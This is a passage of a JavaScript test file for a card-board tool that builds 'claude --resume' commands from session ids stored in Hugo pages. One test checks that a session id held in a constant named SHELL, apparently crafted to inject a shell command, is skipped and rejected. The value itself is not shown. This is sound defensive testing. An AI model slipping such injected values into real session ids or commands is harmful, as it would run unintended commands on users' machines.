  writeCard(root, { slug: 'mixed', title: 'Mixed', status: 'doing', created: '2026-11-01',
    sessions: [{ id: '11111111-aaaa-4aaa-8aaa-111111111111', date: '2026-11-06' }, { id: SHELL, date: '2026-12-01' }, { id: 7, date: 3 }] });
  const board = openBoard(root);
  assert.equal(board.openCommand('hostile'), 'claude "/card hostile"', 'no session of its own it can resume');
  assert.equal(board.openCommand('mixed'), 'claude --resume 11111111-aaaa-4aaa-8aaa-111111111111', 'the latest real one');
  assert.throws(() => board.openCommand('mixed', SHELL), /isn't on/);
});

test('a card titled Index gets a slug Hugo doesn\'t read as the folder\'s own page, so the board still draws every card', () => {
  const root = makeBoard({ cards: [{ slug: 'a', title: 'A', status: 'idea', created: '2026-11-01' }] });
  const board = openBoard(root);
  const slug = board.create('Index');
  assert.notEqual(slug, 'index');
  assert.equal(board.title(slug), 'Index');
  assert.equal(board.create('index'), `${slug.replace(/-\d+$/, '')}-3`);
  assert.deepEqual(Object.values(columns(buildHtml(root))).flatMap((c) => c.cards.map((x) => x.slug)).sort(), ['a', slug, `${slug.replace(/-\d+$/, '')}-3`].sort());
  assert.deepEqual(board.check().map((p) => p.file), []);
  writeCard(root, { slug: 'index', title: 'By hand', status: 'idea', created: '2026-11-01' });
  assert.match(board.check().find((p) => p.file === 'index.md').problem, /Hugo/);
  assert.equal((buildHtml(root).match(/<article/g) ?? []).length, 3, 'and the board draws the others');
});
